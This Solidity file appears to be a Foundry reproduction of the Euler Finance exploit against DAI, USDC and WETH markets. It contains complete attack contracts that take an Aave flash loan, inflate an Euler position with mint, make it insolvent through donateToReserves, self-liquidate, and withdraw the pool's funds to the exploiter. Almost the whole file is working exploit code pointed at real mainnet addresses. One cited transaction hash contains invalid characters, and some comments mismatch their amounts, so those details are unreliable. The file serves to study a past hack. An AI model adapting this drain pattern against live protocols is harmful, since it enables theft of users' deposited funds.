// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

// import "@openzeppelin/contracts/interfaces/IERC20.sol";
import "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
// import "@uniswap-v2-core/contracts/interfaces/IUniswapV2Pair.sol";
// import "@uniswap-v3-periphery/contracts/interfaces/ISwapRouter.sol";
import { Test, console } from "forge-std/Test.sol";


interface ILendingPool {
    function flashLoan(
        address receiverAddress,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata modes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

interface IeToken is IERC20{
    function deposit(uint256 subAccountId, uint256 amount) external; // selector 0x6e553f65
    function withdraw(uint256 subAccountId, uint256 amount) external;
    function borrow(uint256 subAccountId, uint256 amount) external;
    function mint(uint256 subAccountId, uint256 amount) external;
    function donateToReserves(uint256 subAccountId, uint256 amount) external;
    function convertBalanceToUnderlying(uint256 shares) external view returns (uint256);
}
interface IdToken is IERC20{
    function borrow(uint256 subAccountId, uint256 amount) external;
    function mint(uint256 subAccountId, uint256 amount) external;
    function balanceOfUnderlying(address account) external view returns (uint256);
    function repay(uint256 subAccountId, uint256 amount) external;
}

interface IWETH is IERC20 {
    function deposit(uint256 amount) external payable;
    function withdraw(uint256 amount) external;
}

interface IEulerMarkets {
    function enterMarket(uint subAccountId, address newMarket) external;
    function getEnteredMarkets(address account) external view returns (address[] memory);
    function interestAccumulator(address underlying) external view returns (uint256);
}

interface IEulerPool {
    function getAccountStatus(address account) external view returns (uint256 status);
}

enum Target {
    DAI,
    USDC,
    WETH
}

/** @dev
* This/these contracts are the complete attack with the generic logic for all the Euluer exploit attacks (DAI, USDC, WETH)
* Refer to "EulerAttack.sol" for my initial run through of the logic for just the DAI attack
* DAI Tx hash: https://etherscan.io/tx/0xc310a0affe2169d1f6feec1c63dbc7f7c62a887fa48795d327d4d2da2d6b111d
* WETH tx hash: https://etherscan.io/tx/0x465a6780145f1efe3ab52f94c006065575712d2003d83d85481f3d110ed131d9
* USDC tx hash: https://etherscan.io/tx/0x1e2b3c4d5e6f7a8b9c0d1e2f3a4b5c6d7e8f9a0b1c2d3e4f5a6b7c8d9e0f1g2h
*/
contract EulerExploiterComplete {

    using SafeERC20 for IERC20;

    address EULER_POOL = 0x27182842E098f60e3D576794A5bFFb0777E025d3; //I thnk pool is the best name??? I don't think we interact with it directly but need to approve it for deposits
    // IEulerMarkets public constant EULER_MARKETS = IEulerMarkets(0x3520d5A913427E6f0D6A83e07CcB7c3415A9Ed5e);

    ILendingPool public constant AAVE_LENDING_POOL = ILendingPool(0x7d2768dE32b0b80b7a3454c06BdAc94A69DDc7A9);

    // Token addresses
    address constant DAI_ADDR = 0x6B175474E89094C44Da98b954EedeAC495271d0F;
    address constant eDAI_ADDR = 0xe025E3ca2bE02316033184551D4d3Aa22024D9DC;
    address constant dDAI_ADDR = 0x6085Bc95F506c326DCBCD7A6dd6c79FBc18d4686;

    address constant USDC_ADDR = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    address constant eUSDC_ADDR = 0xEb91861f8A4e1C12333F42DCE8fB0Ecdc28dA716;
    address constant dUSDC_ADDR = 0x84721A3dB22EB852233AEAE74f9bC8477F8bcc42;

    address constant WETH_ADDR = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant eWETH_ADDR = 0x1b808F49ADD4b8C6b5117d9681cF7312Fcf0dC1D;
    address constant dWETH_ADDR = 0x62e28f054efc24b26A794F5C1249B6349454352C;

    constructor() {
        
    }

    function attack(Target _target) external {
        console.log("INSIDE ATTACK FUNCTION");
        // console.log("msg sender: ", msg.sender);
        // console.log("this address", address(this));

        address[] memory assets = new address[](1);
        // assets[0] = address(DAI);

        uint256[] memory amounts = new uint256[](1);
        // amounts[0] = 30_000_000e18; // 20,000,000 DAI (18 decimals)
        
        uint256[] memory modes = new uint256[](1);
        modes[0] = 0; // 0 for no debt

        bytes memory params;

        if (_target == Target.DAI) {
            assets[0] = address(DAI_ADDR);
            amounts[0] = 30_000_000e18; // 30 million DAI
            params = abi.encode(
                DAI_ADDR,
                eDAI_ADDR,
                dDAI_ADDR
            );
        } else if (_target == Target.USDC) {
            assets[0] = address(USDC_ADDR);
            amounts[0] = 210_000_000e6; // 30 million USDC (6 decimals)
            params = abi.encode(
                USDC_ADDR,
                eUSDC_ADDR,
                dUSDC_ADDR
            );
        } else if (_target == Target.WETH) {
            assets[0] = address(WETH_ADDR);
            amounts[0] = 20_895e18; // 30,000 WETH (18 decimals)
            params = abi.encode(
                WETH_ADDR,
                eWETH_ADDR,
                dWETH_ADDR
            );
        } else {
            revert("Invalid target");
        }


        AAVE_LENDING_POOL.flashLoan(
            address(this), // receiver
            assets, // assets
            amounts, // amounts
            modes, // modes (0 = no debt)
            address(this), // onBehalfOf
            params, // params
            0 // referralCode
        );

        string[3] memory tokenNames = ["DAI", "USDC", "WETH"];
        // console.log("Target: ", tokenNames[uint256(_target)]);
        console.log("Flashloan completed for asset: ", tokenNames[uint256(_target)]);

    }

    function executeOperation(
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address initiator,
        bytes calldata params
  ) external returns (bool) {
        console.log("INSIDE EXECUTE OPERATION");
        // console.log("address(this): ", address(this));
        // console.log("DAI BALANCE: ", DAI.balanceOf(address(this)));

        (address tokenAddr, address eTokenAddr, address dTokenAddr) = abi.decode(params, (address, address, address));

        secondExploitContract secondContract = new secondExploitContract();
        // console.log("Second contract address: ", address(secondContract));

        (bool success, ) = address(secondContract).delegatecall(
            abi.encodeWithSignature(
                "enterMarket(address,address,address)",
                tokenAddr,
                eTokenAddr,
                dTokenAddr
            )
        );   

        require(success, "Delegatecall to second contract failed");

        for (uint256 i = 0; i < assets.length; i++) {
            uint256 amountOwed = amounts[i] + premiums[i];
            console.log("Amount owed for asset %s: %s", assets[i], amountOwed);
            console.log("Balance before repayment: %s", IERC20(assets[i]).balanceOf(address(this)));
            console.log(amountOwed <= IERC20(assets[i]).balanceOf(address(this)));
            IERC20(assets[i]).approve(address(AAVE_LENDING_POOL), amountOwed);
        }
        initiator;params;
        return true;
    }
}

contract secondExploitContract {

    using SafeERC20 for IERC20;

    address EULER_POOL = 0x27182842E098f60e3D576794A5bFFb0777E025d3; //I thnk pool is the best name??? I don't think we interact with it directly but need to approve it for deposits
    // IEulerMarkets public constant EULER_MARKETS = IEulerMarkets(0x3520d5A913427E6f0D6A83e07CcB7c3415A9Ed5e);

    ILendingPool public constant AAVE_LENDING_POOL = ILendingPool(0x7d2768dE32b0b80b7a3454c06BdAc94A69DDc7A9);

    // Generic interfaces
    IERC20 public Token;
    IeToken public eToken;
    IdToken public dToken;

    constructor() {        
    }

    // function exec() external {
    //     console.log("INSIDE SECOND CONTRACT");
    //     console.log(msg.sender);
    //     enterMarket();
    // }

    function enterMarket(address _token, address _eToken, address _dToken) public {
        console.log("INSIDE SECOND CONTRACT ENTER MARKET");
        Token = IERC20(_token);
        eToken = IeToken(_eToken);
        dToken = IdToken(_dToken);

        uint256 depositAmount = eToken.balanceOf(address(this)) * 2 / 3;

        Token.forceApprove(address(EULER_POOL), depositAmount);
        eToken.deposit(0, depositAmount);

        uint256 mintAmount = eToken.balanceOf(address(this)) * 10;
        eToken.mint(0, mintAmount);

        depositAmount = eToken.balanceOf(address(this));

        Token.forceApprove(address(EULER_POOL), depositAmount); //
        eToken.deposit(0, depositAmount); // Deposit the rest of the borrowed DAI to make position healthier
        console.log("deposited rest of borrowed Token to make position healthier");
        // console.log("eDAI Gained from second deposit: ", (eDAI.balanceOf(address(this)) - eDAIBalance)/1e18);
        // console.log("dDAI Gained from second deposit: ", dDAI.balanceOf(address(this)) - dDAIBalance);
        // console.log("DAI Gained from second deposit: ", DAI.balanceOf(address(this)) - DAIBalance);

        eToken.mint(0, mintAmount); // Mint more eDAI to increase the position health

        console.log("Token BALANCE AFTER SECOND MINT: ", Token.balanceOf(address(this)));
        console.log("eToken BALANCE AFTER SECOND MINT: ", eToken.balanceOf(address(this)));
        console.log("dToken BALANCE AFTER SECOND MINT: ", dToken.balanceOf(address(this)));

        // uint256 status = IEulerPool(EULER_POOL).getAccountStatus(address(this));
        // console.log("Euler Account Status: ", status);

        eToken.donateToReserves(0, 100_000_000e18); // Donate 100,000,000 eToken to reserves to make position healthy

        console.log("Token BALANCE AFTER DONATE TO RESERVES: ", Token.balanceOf(address(this)));
        console.log("eToken BALANCE AFTER DONATE TO RESERVES: ", eToken.balanceOf(address(this)));
        console.log("dToken BALANCE AFTER DONATE TO RESERVES: ", dToken.balanceOf(address(this)));

        // address[] memory test = IEulerMarkets(0x3520d5a913427E6F0D6A83E07ccD4A4da316e4d3).getEnteredMarkets(address(this)); // Enter the market for DAI - nvm this was not needed
        // console.log("Entered Markets: ", test.length);

        console.log("Exploit msg.sender: ", msg.sender);
        // console.log("Exploit address: ", address(this));

        new EulerExploitLiquidator(address(this), address(Token), address(eToken), address(dToken));

    }
}

interface IEulerLiquidation {
    function liquidate(
        address violator,
        address underlying, // the debt asset (DAI)
        address collateral, // the collateral asset (also DAI in this leg)
        uint repay,         // how much of violator’s DAI debt you’ll repay (in underlying units)
        uint minYield       // min eToken “yield” you expect (slippage guard)
    ) external;
    struct LiquidationOpportunity {
        uint repay;
        uint yield;
        uint healthScore;
        uint baseDiscount;
        uint discount;
        uint conversionRate;
    }
    function checkLiquidation(
        address liquidator,
        address violator,
        address underlying, // debt asset (DAI)
        address collateral  // collateral asset (DAI for the DAI leg)
    ) external returns (LiquidationOpportunity memory);
}

contract EulerExploitLiquidator {

    address EULER_POOL = 0x27182842E098f60e3D576794A5bFFb0777E025d3;

    // IERC20 DAI = IERC20(0x6B175474E89094C44Da98b954EedeAC495271d0F); 

    // IeToken eDAI = IeToken(0xe025E3ca2bE02316033184551D4d3Aa22024D9DC); // Euler Equity DAI
    // IdToken dDAI = IdToken(0x6085Bc95F506c326DCBCD7A6dd6c79FBc18d4686); // Euler Debt DAI

    IEulerLiquidation public constant EulerLiquidation = IEulerLiquidation(0xf43ce1d09050BAfd6980dD43Cde2aB9F18C85b34); // Liquidation proxy
    IEulerMarkets public constant EulerMarkets = IEulerMarkets(0x3520d5a913427E6F0D6A83E07ccD4A4da316e4d3); // Euler Markets

     // Generic interfaces
    IERC20 public Token;
    IeToken public eToken;
    IdToken public dToken;

    constructor(address _proposer, address _token, address _eToken, address _dToken) {
        console.log("INSIDE LIQUIDATOR CONTRACT");
        Token = IERC20(_token);
        eToken = IeToken(_eToken);
        dToken = IdToken(_dToken);
        
        // console.log(dDAI.balanceOfUnderlying(msg.sender));
        uint256 shares = dToken.balanceOf(msg.sender);
        console.log(shares);
        // uint256 acc = IEulerMarkets(0x3520d5a913427E6F0D6A83E07ccD4A4da316e4d3).interestAccumulator(address(DAI));
        // uint256 debt = (shares * acc) / 1e27;
        // console.log("Debt: ", debt);

        IEulerLiquidation.LiquidationOpportunity memory liq = EulerLiquidation.checkLiquidation(address(this), msg.sender, _token, _token);
        console.log("Liquidation Opportunity - repay: ", liq.repay);
        console.log("Liquidation Opportunity - yield: ", liq.yield);
        console.log("Liquidation Opportunity - healthScore: ", liq.healthScore);
        console.log("Liquidation Opportunity - baseDiscount: ", liq.baseDiscount);
        console.log("Liquidation Opportunity - discount: ", liq.discount);
        console.log("Liquidation Opportunity - conversionRate: ", liq.conversionRate);

        EulerLiquidation.liquidate(
            msg.sender, _token, _token, liq.repay, liq.yield
        );
        
        console.log("Liquidation complete");
        console.log("Token BALANCE: ", Token.balanceOf(address(this)));
        console.log("eToken BALANCE: ", eToken.balanceOf(address(this)));
        console.log("dToken BALANCE: ", dToken.balanceOf(address(this)));
        console.log("Token BALANCE OF exploiter: ", Token.balanceOf(msg.sender));
        console.log("eToken BALANCE OF exploiter: ", eToken.balanceOf(msg.sender));
        console.log("dToken BALANCE OF exploiter: ", dToken.balanceOf(msg.sender));
        
        //312 > 2260

        // DAI.approve(address(EULER_POOL), eDAI.balanceOf(address(this))); //
        // dDAI.repay(0, liq.repay); // Repay all dDAI
        // console.log("Repaid all dDAI");
        // console.log("DAI BALANCE AFTER REPAY: ", DAI.balanceOf(address(this)));
        // console.log("eDAI BALANCE AFTER REPAY: ", eDAI.balanceOf(address(this)));
        // console.log("dDAI BALANCE AFTER REPAY: ", dDAI.balanceOf(address(this)));
        // eDAI.approve(address(EULER_POOL), eDAI.balanceOf(address(this))); // Approve eDAI for withdrawal
        // dDAI.approve(address(EULER_POOL), dDAI.balanceOf(address(this))); // Approve dDAI for repayment
        // dDAI.repay(0, dDAI.balanceOf(address(this))); // Repay all dDAI

        //You know what looking at the tx I'm pretty sure they just withdrew all eDAI they could, and left the position open
        
        //collateral in underlying
        uint256 eShares = eToken.balanceOf(address(this));
        uint256 C = eToken.convertBalanceToUnderlying(eShares);
        console.log("Collateral in underlying: ", C); // Convert to human-readable format
        // debt in underlying
        uint256 dShares = dToken.balanceOf(address(this));
        uint256 acc = EulerMarkets.interestAccumulator(address(Token)); // 1e27
        uint256 D = (dShares * acc) / 1e27;
        console.log("Debt in underlying: ", D); // Convert to human-readable format
        uint256 amounttoWithdraw = C - D -1e18; // Amount to withdraw in underlying units
        console.log("Amount to withdraw in underlying units: ", amounttoWithdraw);
        console.log("Token balance of Pool:", Token.balanceOf(EULER_POOL)); //oh hahaha I was wondering why the HELL my amount to withdraw was reverting... THE POOL DOESN'T HAVE ENOUGH Token
        if (amounttoWithdraw > Token.balanceOf(EULER_POOL)) {
            amounttoWithdraw = Token.balanceOf(EULER_POOL);
        }
        eToken.withdraw(0, amounttoWithdraw); // Withdraw all eToken to Token
        console.log("Withdrew all eToken to Token");
        console.log("Token BALANCE AFTER WITHDRAW: ", Token.balanceOf(address(this)));
        console.log("eToken BALANCE AFTER WITHDRAW: ", eToken.balanceOf(address(this)));
        console.log("dToken BALANCE AFTER WITHDRAW: ", dToken.balanceOf(address(this)));

        // console.log("Liquidator msg.sender: ", msg.sender);

        Token.transfer(_proposer, Token.balanceOf(address(this))); // Transfer all Token to the exploiter
        console.log("Proposer:" , _proposer);
    }

    
    
}